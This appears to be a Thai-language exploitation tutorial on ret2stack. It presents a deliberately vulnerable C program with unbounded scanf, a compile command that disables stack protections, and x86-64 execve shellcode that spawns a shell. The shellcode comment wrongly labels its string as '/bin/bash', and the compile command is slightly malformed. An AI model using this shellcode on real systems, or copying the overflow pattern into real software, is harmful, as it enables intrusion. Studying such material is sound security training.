---
title: Stack Shellcode (ret2stack)
description: ไม่มี win ให้ jump ก็ใส่ shellcode ลง stack แล้วกระโดดไปรันเอง
updated: 2025-07-24
order: 40
---

> [!TIP] 💡 แนวคิด
> ปกติแล้วในการโจมตีจริงๆ มันไม่ได้มี `win` มาให้เรา jump เข้าไปเนาะ แล้วต้องทำยังไงถึงจะสามารถ `pwn` โปรแกรมได้?

## 📌 ret2stack ?
**ret2stack** คือเทคนิคที่ใช้ใน buffer overflow เพื่อควบคุม flow ของโปรแกรมโดยการเขียน `shellcode` ลงใน stack และเปลี่ยน return address ให้รัน shellcode นั้นบน stack ได้เลย

> shellcode คือ assembly instruction โดยเขียนเป็น bytecode เพื่อให้ cpu สามารถอ่านได้

---

## 🔐 NX - Security Mechanism

![nx-bit](/images/pwnbook/ret2stack1.png)
หากระบบเปิดใช้งาน NX (No-eXecute bit)

- Stack จะไม่สามารถ execute ได้ `rw-`
- เพราะฉนั้น ถ้าเกิด `jmp` ไปรันได้ ก็จะ sigsegv อยู่ดี

### ❗ ดังนั้น
**ret2stack ใช้ไม่ได้ถ้า NX เปิดอยู่**

## 🧪 ตัวอย่างโปรแกรมที่ปิด NX

```c
#include <stdio.h>
int main(int argc, char** argv) 
{
	char			input[0x10];
	setbuf(stdin, 0);
	setbuf(stdout, 0);
	printf("Input Address : %p", input);
	scanf("%s", input);
	
}
```

```bash
gcc main -o chall -fno-stack-protector -z execstack -no-pie
```

---

## ⚙️ วิธีทำ ret2stack
เมื่อพูดถึง Shellcode เราก็จะควรพูดถึง
[syscall table](https://chromium.googlesource.com/chromiumos/docs/+/master/constants/syscalls.md#x86_64-64_bit)
เวลาเราเรียกใช้ Function ต่าง ๆ เช่น `write` หรือ `read` หรือแม้แต่ `execv` ทุกอย่างจะ sink ลงไปหา `syscall` ครับ
1. เขียน `shellcode` ลงใน stack
```asm
mov rax, 0x68732f6e69622f ;/bin/bash
push rax
push rsp
pop rdi
xor eax, eax
push rax
mov al, 59
push rsp
pop rdx
push rsp
pop rsi
syscall
```
Shellcode ด้านบนสรุปง่ายๆ มันก็คือการ
`execv("/bin/bash", {0}, {0})`

2. ทำ buffer overflow ไปทับ `return address` และ ใส่ address ที่ point ไปยัง `shellcode` บน stack

![stack](/images/pwnbook/ret2stack2.png)

และเมื่อมีการเรียกใช้ `ret` โปรแกรมก็จะ redirect ไปที่ `stack` เพื่อรัน `shellcode` ของเราครับ ^^

---

## 🔐 สรุปความต่าง NX และ ret2stack

| Feature      | NX Enabled     | NX Disabled     |
|--------------|----------------|-----------------|
| ret2stack ได้ไหม | ❌ ไม่ได้       | ✅ ได้    |
| ต้องใช้เทคนิคอะไร | ret2win / ROP  | shellcode ตรงๆ |

